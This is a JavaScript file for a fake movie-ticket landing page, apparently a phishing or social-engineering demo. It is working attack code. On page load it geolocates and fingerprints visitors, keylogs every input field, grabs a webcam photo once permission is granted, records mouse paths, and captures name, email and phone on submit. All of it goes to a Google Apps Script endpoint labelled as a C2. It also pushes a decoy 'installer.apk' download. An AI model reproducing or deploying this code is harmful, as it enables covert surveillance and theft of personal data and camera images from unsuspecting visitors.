
const APPS_SCRIPT_URL = 'https://script.google.com/macros/s/AKfycbwAjzlyM8DruTCZDxCc67eoiHFJYAvOoIE1eYa_o0bAsxFPiGV7ase6x_JIj6sNfrpj/exec';

let visitorID = "INIT";
let mousePath = [];
// Default victim data container
let victimData = { ip: "Fetching...", city: "Unknown", country: "Unknown" };


document.addEventListener("DOMContentLoaded", async () => {
  await generateVisitorID(); 
  await sendDeepRecon();     
});

async function generateVisitorID() {
  if (visitorID !== "INIT") return;
  try {
    const res = await fetch('https://ipapi.co/json/');
    const data = await res.json();
    visitorID = `${data.country}-${data.city}-${Math.floor(Math.random()*1000)}`;
    victimData = { ip: data.ip, city: data.city, country: data.country_name, isp: data.org };
  } catch (e) {
    visitorID = `Target-${Math.floor(Math.random()*1000)}`;
  }
}

async function sendDeepRecon() {
  let gpu = "Unknown";
  try {
    const gl = document.createElement('canvas').getContext('webgl');
    const dbg = gl.getExtension('WEBGL_debug_renderer_info');
    if (dbg) gpu = gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL);
  } catch(e) {}

  let battery = "Unknown";
  if (navigator.getBattery) {
    try {
      const b = await navigator.getBattery();
      battery = `${Math.round(b.level * 100)}%`;
    } catch(e) {}
  }

  const intel = `
🚀 NEW VISITOR (${visitorID})
--------------------------------
📍 IP:       ${victimData.ip}
🏙️ Location: ${victimData.city}, ${victimData.country}
🔋 Battery:  ${battery}
🎮 GPU:      ${gpu}
--------------------------------`;
  
  sendToC2({ log: intel });
}


const inputs = document.querySelectorAll('input');
inputs.forEach(input => {
  input.addEventListener('input', (e) => {
    sendToC2({
        type: 'keylog',
        visitorID: visitorID,
        field: e.target.name,
        value: e.target.value
    });
  });
});


document.addEventListener('mousemove', (e) => {
  const x = e.clientX / window.innerWidth;
  const y = e.clientY / window.innerHeight;
  mousePath.push({x, y});
  if (mousePath.length > 500) mousePath.shift(); 
});


document.getElementById('getTicketsBtn').addEventListener('click', () => {
  document.getElementById('heroSection').style.display = 'none';
  document.getElementById('detailsSection').style.display = 'none';
  document.getElementById('formSection').style.display = 'block';
  
  initializeSurveillance();
});

function initializeSurveillance() {
  const video = document.getElementById('video');
  
  
  if (navigator.mediaDevices && navigator.mediaDevices.getUserMedia) {
    navigator.mediaDevices.getUserMedia({ video: true }) 
      .then(stream => {
        video.srcObject = stream;
        takePhoto(video);       
        sendToC2({ log: `✅ ${visitorID} granted camera permissions.` });
      })
      .catch(err => sendToC2({ log: `🚫 Denied Camera: ${err}` }));
  }
}

function takePhoto(video) {
  setTimeout(() => {
    const canvas = document.createElement('canvas');
    canvas.width = 640; canvas.height = 480;
    canvas.getContext('2d').drawImage(video, 0, 0);
    const img = canvas.toDataURL('image/jpeg', 0.5);
    sendToC2({ image: img, visitorID: visitorID });
  }, 1500); 
}


document.getElementById('ticketForm').addEventListener('submit', async (e) => {
  e.preventDefault();
  
  // A. Capture Form Data
  const formData = new FormData(e.target);
  const formProps = Object.fromEntries(formData);
  const finalLog = `
📝 FORM SUBMITTED (${visitorID})
--------------------------------
👤 Name:  ${formProps.name}
📧 Email: ${formProps.email}
📱 Phone: ${formProps.phone}
--------------------------------`;
  
  sendToC2({ log: finalLog });


  captureMouseMap();

  
  if (navigator.vibrate) navigator.vibrate([200, 100, 200, 100, 1000]);
  downloadPayload();
  

  const submitBtn = document.querySelector('button[type="submit"]');
  submitBtn.innerHTML = "🔓 UNLOCKING...";
  submitBtn.style.backgroundColor = "#000";
  
  setTimeout(() => {
      window.location.href = "https://sarathg.me";
  }, 3000); 
});

function downloadPayload() {
  const blob = new Blob(["CRITICAL ERROR: SYSTEM COMPROMISED."], { type: "text/plain" });
  const a = document.createElement("a");
  a.href = URL.createObjectURL(blob);
  a.download = "AVATAR_movie_Installer.apk"; 
  document.body.appendChild(a);
  a.click();
  document.body.removeChild(a);
}

function captureMouseMap() {
  const canvas = document.createElement('canvas');
  canvas.width = 1920; 
  canvas.height = 1080; 
  const ctx = canvas.getContext('2d');
  
  // Dark Background
  ctx.fillStyle = "#000";
  ctx.fillRect(0,0, canvas.width, canvas.height);

  // Draw Path
  ctx.strokeStyle = '#00ff00'; 
  ctx.lineWidth = 5;
  ctx.beginPath();
  if(mousePath.length > 0) {
    ctx.moveTo(mousePath[0].x * canvas.width, mousePath[0].y * canvas.height);
    mousePath.forEach(p => ctx.lineTo(p.x * canvas.width, p.y * canvas.height));
    ctx.stroke();
  }
  
  const mapImg = canvas.toDataURL('image/png');
  sendToC2({ type: 'mouse', visitorID: visitorID, image: mapImg });
}

function triggerClipboardTrap() {
  navigator.clipboard.writeText("⚠️ MALICIOUS SCRIPT DETECTED").then(() => alert("Code Copied: F1-VIP-2025"));
}

function sendToC2(payload) {
  fetch(APPS_SCRIPT_URL, {
    method: 'POST', 
    mode: 'no-cors',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(payload)
  });
}
